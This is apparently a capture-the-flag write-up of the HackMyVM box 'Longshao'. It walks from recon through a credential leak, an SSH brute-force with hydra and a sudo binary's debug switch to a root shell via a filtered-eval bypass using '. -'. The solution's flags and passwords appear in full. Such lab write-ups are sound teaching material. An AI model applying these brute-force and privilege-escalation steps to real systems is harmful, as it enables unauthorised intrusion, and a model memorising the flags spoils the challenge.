# Longshao — Writeup

**Platform:** HackMyVM
**Target IP:** 172.16.63.135 (VMware host-only, vmnet1)
**Attacker IP:** 172.16.63.1
**OS:** Alpine Linux (kernel 7.0.10-0-stable, fictional version string)
**Difficulty:** Medium

---

## Recon

I started with a standard nmap sweep:

```bash
nmap -sC -sV 172.16.63.135
```

```
22/tcp open  ssh     OpenSSH 10.3 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.67 ((Unix))
```

Only two open ports, SSH and Apache. The page title came back in Chinese, "Maze 内部管理系统 - 登录" ("Maze Internal Management System - Login"), which told me straight away this box had a naming theme I'd need to pay attention to.

I ran a quick extension fuzz first to confirm the tech stack, then moved into directory enumeration:

```bash
ffuf -u http://172.16.63.135/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -e .php,.html,.txt,.bak,.zip -mc all -fc 404 -o ffuf-dirs.json
```

```
index.php       [200, 2574B]
dashboard.php   [200, 1572B]
server-status   [403, 316B]
```

A tiny attack surface, just two PHP pages. I also threw nuclei at it out of habit, but it only came back with info-level noise (missing security headers, PHP 8.2.31 fingerprint via tech-detect). Nothing actionable there, so I moved straight to manually reviewing the two pages I had.

---

## Foothold — into `baolong` via a credential leak on `dashboard.php`

`index.php` turned out to be a login form, and the credentials were sitting right in the page source:

```php
$target_user = "admin";
$target_pass = "mexico";
```

Logging in as `admin:mexico` gave me a 302 redirect to `dashboard.php`. That page then displayed SSH credentials to anyone who'd authenticated, thanks creator :p

> 👉 SSH 凭据：**baolong:jinhua**
> \* 请相关运维人员（暴龙）见字立刻登录服务器并修改初始密码！

I grabbed a screenshot of the dashboard for my evidence folder before moving on, since I like keeping the GUI moments documented alongside the terminal logs.

With those creds I went straight in over SSH:

```bash
ssh baolong@172.16.63.135
# password: jinhua
```

```bash
baolong@longshao:~$ cat user.txt
flag{user-3408c2a9ca636da4a40f054eea401fd9}
```

User flag secured without touching any tooling beyond nmap and ffuf, which felt good.

I also noted a second Chinese line on `dashboard.php` that I didn't fully appreciate the significance of until later:

> "系统核心逻辑正在向 **C 语言黑盒** 迁移"
> ("System core logic is being migrating to a C-language black box.")

In hindsight this was the box designer telling me outright that a custom C binary was waiting somewhere in the privesc chain. I filed it away but didn't act on it immediately, which cost me time later.

---

## Privesc Stage 1 — `baolong` to `chaojibaolong`, the hydra I should have run first

### Where I burned my time

`sudo -l` as baolong came back empty, so I went hunting for SUID binaries:

```
/bin/umount /bin/bbsuid /bin/mount
/usr/bin/expiry /usr/bin/chsh /usr/bin/chage /usr/bin/passwd
/usr/bin/gpasswd /usr/bin/sudo /usr/bin/chfn
/usr/sbin/suexec
```

Two of these stood out as non-default: `/bin/bbsuid` (Alpine's whitelisted busybox SUID wrapper) and `/usr/sbin/suexec`, which was owned by root and set-UID.

I spent a genuinely frustrating stretch here. I tried a 2013 information-disclosure CVE against `suexec` and got nowhere, then pivoted to `bbsuid`, only to find it was a setuid executable I didn't even have read permission on. Both were dead ends.

I also noticed two other accounts on the box, `chaojibaolong` and `chaojiwudilong`, with world-executable but empty home directories. I tried the obvious guesses against both (`jinhua`, `baolong`, the username itself) directly through `su`, and every single one failed.

### The lesson I should have learned earlier

Eventually I ran hydra against SSH for `chaojibaolong` with rockyou:

```bash
hydra -l chaojibaolong -P ~/Documents/CTF/rockyou.txt ssh://172.16.63.135
```

It cracked in seconds:

```
[22][ssh] host: 172.16.63.135   login: chaojibaolong   password: love123
```

Looking back, I should have kicked this off in the background the moment I landed on `baolong`, before I ever went down the bbsuid/suexec rabbit hole. It cost me maybe twenty seconds to run and would have unblocked me hours earlier if I'd started it in parallel with my manual enumeration instead of after.

---

## Privesc Stage 2 — `chaojibaolong` to `chaojiwudilong` via `check_parser --debug`

### The sudo rule

```bash
chaojibaolong@longshao:~$ sudo -l
User chaojibaolong may run the following commands on longshao:
    (ALL : ALL) NOPASSWD: /usr/local/bin/check_parser
```

### Reading the gatekeeper script

```bash
$ cat /usr/local/bin/check_parser
#!/bin/sh

if [ "$(id -u)" -ne 0 ]; then
  echo "syslog-rotate: general protection fault: permission denied." >&2
  exit 1
fi

if [ -z "$1" -a ! -f "$1" ]; then
    echo "Usage: $(basename $0) <target_spool_path> [--force-cron]"
    exit 1
fi

exec /opt/internal/parser_core "$@"
```

I caught the bug in the input check pretty quickly once I actually sat down and read it line by line: `-a` is a logical AND, not OR, so `[ -z "$1" -a ! -f "$1" ]` only fires the usage message when `$1` is empty. Any non-empty argument, even a path that doesn't exist, sails past that check and reaches `parser_core`.

### Pulling strings on the C binary

```bash
strings /opt/internal/parser_core
```

```
[!] Security Violation: Core parser must retain eUID 0.
[!] Compliance Error: Only *.log files are authorized.
[!] Path Restriction: Access denied.
[*] DevSecOps Emergency Notice: Switching context...
[+] Analysis completed successfully.
--debug
.log
/tmp/
chaojiwudilong
/bin/su
```

This was one of my favorite moments in the whole box. A single `strings` pass on a compiled binary handed me both undocumented flags (`--debug`, `--force-cron`), the exact target username for the privilege handoff (`chaojiwudilong`), and the mechanism (`/bin/su`). That's about as clear a signpost as a challenge author can leave without literally writing the answer.

### Triggering the switch

I tried the flags in isolation first and got compliance errors, since the binary insists on a `.log` file. So I gave it a `.log` path that simply didn't exist yet:

```bash
sudo /usr/local/bin/check_parser /tmp/lol.log --debug
```

```
=================================================
  ChaoJiBaoLong Log Analyser - Security Core v3
=================================================
[!] Error: Target log file not found.
[*] DevSecOps Emergency Notice: Switching context...
chaojiwudilong@longshao:~$
```

Honestly I almost missed it. I'd been half-expecting a sudo password prompt or some other gate, and instead the "emergency fallback" (a `/bin/su chaojiwudilong` call baked into the binary itself) just dropped me straight into a `chaojiwudilong` shell, no authentication needed, because the binary was already executing as root via sudo. I had to double back and reread my own terminal output to confirm I'd actually landed there.

---

## Privesc Stage 3 — `chaojiwudilong` to `root` via a filtered eval

### Finding the trap

Once I was in as `chaojiwudilong`, I went looking for more sudo rights and found `/usr/local/bin/a.sh`, which contained this:

```sh
PATH=/usr/bin
cd /tmp
read CMD < <(head -n1 | tr -d "[A-Za-z0-9/]")
eval "$CMD"
```

It reads the first line of input, strips out every letter, digit, forward slash, and literal bracket character, then `eval`s whatever survives, as root.

What's left in the allowed alphabet is roughly:

```
` ~ ! @ # $ % ^ & * ( ) - _ + = { } \ | ; : ' " , . < > ? and whitespace
```

### Getting the payload right

My first few attempts failed because I wasn't thinking about tokenization. I tried `.-` and `\-` and both errored out as "command not found", since bash was reading them as a single unbroken token rather than a command plus an argument.

The fix was embarrassingly simple once I saw it: a space. `.` is bash's `source` builtin, and `-` can be a filename. I dropped a shell into a file literally named `-`:

```bash
echo "/bin/bash" >> /tmp/-
```

Since the script had already done `cd /tmp`, and since `.` and `-` both survive the `tr` filter untouched, feeding it `. -` (with the space) as the first line let `source` find `/tmp/-` and execute `/bin/bash` inside the script's own shell context, which was running as root via sudo:

```bash
chaojiwudilong@longshao:~$ sudo /usr/local/bin/a.sh
. -
root@longshao:/tmp#
```

I actually said out loud "why did that work, I don't even know" the moment it landed, before I'd fully worked through the tokenization logic in my head. Root shell, but `PATH` had been scrubbed to `/usr/bin` by the script, so even `ls` came back as command not found until I restored it:

```bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

### Root flag

```bash
root@longshao:~# cat pass.txt
chaojiheianwudilong

root@longshao:~# cat root.txt
flag{root-e0bf0dabcccb7d4519c0ad4b431aff16}
```

---

## Lessons Learned

1. **Run hydra against every known username as early as possible, in the background.** This was my single biggest time sink on this box. I spent the opening phase of stage-1 privesc grinding through bbsuid and suexec dead ends when a background hydra job, kicked off the moment I saw `chaojibaolong` and `chaojiwudilong` existed, would have unblocked me almost immediately. Twenty seconds of setup against hours of manual enumeration is not a good trade.

2. **`-a` versus `-o` inside `[ ]` tests is a bug I need to keep watching for.** `if [ -z "$1" -a ! -f "$1" ]` only ever fires when `$1` is empty, which makes the file-existence check dead weight. Any time I see input validation written with `-a`, I should stop and re-derive by hand whether it's actually rejecting the input it claims to.

3. **`strings` on a custom SUID or sudo-runnable binary is high leverage and I should reach for it earlier.** `parser_core` handed me the exact flag names, the target user for the context switch, and the mechanism, all from one pass. It turned what looked like an opaque compiled blob into a fully signposted puzzle.

4. **`. -` (source plus a controlled filename) is now a permanent tool in my restricted-eval toolkit.** When a filter strips letters, digits, and slashes but leaves whitespace and a handful of symbols, bash's `source` builtin collapses to a single dot, and a filename I control (a dash, or really any single allowed symbol) becomes the vector.

5. **Tokenization, not just character filtering, decides whether a payload works.** `.-` and `\-` both failed because they read as one token. `. -` worked because the space split it into command and argument. Filters that only strip characters and ignore whitespace boundaries are still vulnerable to this kind of split.

6. **Read the designer's in-app hints as seriously as I read the terminal output.** The "migrating to a C-language black box" line on `dashboard.php` was pointing straight at `parser_core` before I'd even started stage-1 enumeration. I noted it but didn't act on it until I was already deep into the C binary independently, when it could have shaped my approach from the start.

---

## Full Chain Summary

| Stage | From | To | Vector | Key Command / Artifact |
|-------|------|-------|--------|------------------------|
| Recon | — | External view | nmap + ffuf | 22/tcp SSH, 80/tcp Apache, `index.php` + `dashboard.php` |
| Foothold | Anonymous | `baolong` | Hardcoded creds `admin:mexico` in `index.php`; `dashboard.php` displays `baolong:jinhua` post-login | `ssh baolong@172.16.63.135` |
| Lateral 1 | `baolong` | `chaojibaolong` | SSH password brute-force (rockyou) | `hydra -l chaojibaolong -P rockyou.txt ssh://...` → `love123` |
| Lateral 2 | `chaojibaolong` | `chaojiwudilong` | Sudo-runnable `check_parser` with `--debug` on a nonexistent `.log` triggers an embedded `/bin/su chaojiwudilong` | `sudo /usr/local/bin/check_parser /tmp/x.log --debug` |
| Root | `chaojiwudilong` | `root` | Sudo-runnable script `eval`s `tr`-filtered input; used `. -` to `source` a file `/tmp/-` containing `/bin/bash` in a root-EUID context | `sudo /usr/local/bin/a.sh` → input `. -` |

**Flags:**
- `user.txt` (in `/home/baolong/`): `flag{user-3408c2a9ca636da4a40f054eea401fd9}`
- `root.txt` (in `/root/`): `flag{root-e0bf0dabcccb7d4519c0ad4b431aff16}`
- Bonus: `/root/pass.txt` contains `chaojiheianwudilong`, likely the intended password for `chaojiwudilong` if I'd worked out the Chinese naming pattern in advance (超级黑暗无敌龙 / "super dark invincible dragon").
